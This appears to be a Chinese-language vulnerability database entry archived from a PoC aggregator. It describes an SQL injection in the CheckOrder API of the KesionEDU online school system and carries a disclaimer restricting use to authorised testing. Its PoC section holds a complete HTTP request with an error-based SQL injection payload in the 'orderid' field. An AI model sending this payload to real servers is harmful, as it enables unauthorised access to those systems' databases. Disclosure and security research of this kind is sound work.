---
title: KesionEDU科汛在线网校系统 CheckOrder SQL注入漏洞
cve: ''
severity: 高危
type: SQL注入
vendor: ''
product: KesionEDU科汛在线网校系统
published: '2024-08-21'
poc: Public
language: http
source: https://stack.chaitin.com/vuldb/detail/998bacd3-1c91-46de-af91-2eed5fd78474
biupoc_url: https://poc.biu.life/ti/YyzDys6hcOiHd0Zp_KP9rDwfUKJHg0dQmCCADGVS7T3oQC0bfDEJ6WDrMt4p0IcNaepMWc0hro2qoT-8EnNtTPiLR6QoD2-CR7RNuGeX15OsbyMSZMue
references: []
---

# KesionEDU科汛在线网校系统 CheckOrder SQL注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/YyzDys6hcOiHd0Zp_KP9rDwfUKJHg0dQmCCADGVS7T3oQC0bfDEJ6WDrMt4p0IcNaepMWc0hro2qoT-8EnNtTPiLR6QoD2-CR7RNuGeX15OsbyMSZMue) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：SQL注入
- **影响产品**：KesionEDU科汛在线网校系统
- **收录日期**：2024-08-21
- **PoC 状态**：Public

## 描述

SQL注入漏洞是指攻击者通过在Web应用程序的输入字段中插入恶意SQL代码，从而绕过应用程序的安全措施，直接对数据库执行非法操作。这种漏洞通常发生在应用程序未对用户输入进行充分验证和过滤的情况下，使得攻击者能够获取、修改或删除数据库中的数据，甚至可能执行服务器上的任意代码。

## PoC

```http
POST /webapi/APP/CheckOrder HTTP/1.1
Host: 
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:132.0) Gecko/20100101 Firefox/132.0
Accept-Language: zh-CN,zh;q=0.8,zh-TW;q=0.7,zh-HK;q=0.5,en-US;q=0.3,en;q=0.2
Content-Type: application/x-www-form-urlencoded; charset=UTF-8
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:132.0) Gecko/20100101 Firefox/132.0
Accept: application/json, text/javascript, */*; q=0.01
Priority: u=0
Accept-Encoding: gzip, deflate
X-Requested-With: XMLHttpRequest
 
{"orderid":"1' AND 7755 IN (SELECT (CHAR(113)+CHAR(107)+CHAR(112)+CHAR(122)+CHAR(113)+(SELECT (CASE WHEN (7755=7755) THEN CHAR(49) ELSE CHAR(48) END))+CHAR(113)+CHAR(113)+CHAR(107)+CHAR(107)+CHAR(113)))-- Ahbw","apptoken":"1","ordertype":"1"}
```

独立文件：[`pocs/2024/2024_kesionedu科汛在线网校系统-checkorder-sql注入漏洞.http`](../../pocs/2024/2024_kesionedu科汛在线网校系统-checkorder-sql注入漏洞.http)


## 参考链接

- 来源：https://stack.chaitin.com/vuldb/detail/998bacd3-1c91-46de-af91-2eed5fd78474
- 无
